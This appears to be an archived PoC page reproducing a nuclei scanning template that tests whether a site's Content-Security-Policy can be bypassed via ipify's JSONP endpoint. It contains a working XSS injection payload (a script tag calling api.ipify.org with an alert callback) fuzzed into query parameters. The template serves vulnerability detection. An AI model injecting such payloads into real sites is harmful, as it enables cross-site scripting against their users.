---
title: 'ipify-api-csp-bypass: Content-Security-Policy Bypass - Ipify API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Ipify Api
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ipify-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/FjGS2WkbVBcTqzQr0J9IlIfBgcQbg7npNVSMTIljEcg52QjtR4U9nxBHBnyv2EeeeeJk5cWviu9A1bWCJcCrNAckY3K62pUMokaEbVjHpWSabfk
references:
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://payatu.com/blog/content-security-policy/
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
- https://mazinahmed.net/blog/bypassing-csp-by-abusing-jsonp-endpoints/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://stackoverflow.com/questions/67406492/javascript-to-get-client-ip-address-bypassing-browser-extensions
---

# ipify-api-csp-bypass: Content-Security-Policy Bypass - Ipify API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FjGS2WkbVBcTqzQr0J9IlIfBgcQbg7npNVSMTIljEcg52QjtR4U9nxBHBnyv2EeeeeJk5cWviu9A1bWCJcCrNAckY3K62pUMokaEbVjHpWSabfk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Ipify Api
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ipify-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Ipify API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,ipify-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "ipify.org"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: ipify_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.ipify.org/?format=jsonp&callback=alert(1)//"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "ipify_api_csp_xss == true"
# digest: 490a004630440220045f59312f4a7f710dc45b1c6691bdf12c05d157a6ce7b05665a3aa0c548c3620220438904a3027466c508fb15d48cb7d4e584ea38ba1585f945725ce0b729c1eadc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ipify-api-csp-bypass-content-security-policy-bypass-ipify-api.yaml`](../../pocs/2025/2025_ipify-api-csp-bypass-content-security-policy-bypass-ipify-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ipify-api-csp-bypass.yaml
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://payatu.com/blog/content-security-policy/
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
- https://mazinahmed.net/blog/bypassing-csp-by-abusing-jsonp-endpoints/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://stackoverflow.com/questions/67406492/javascript-to-get-client-ip-address-bypassing-browser-extensions
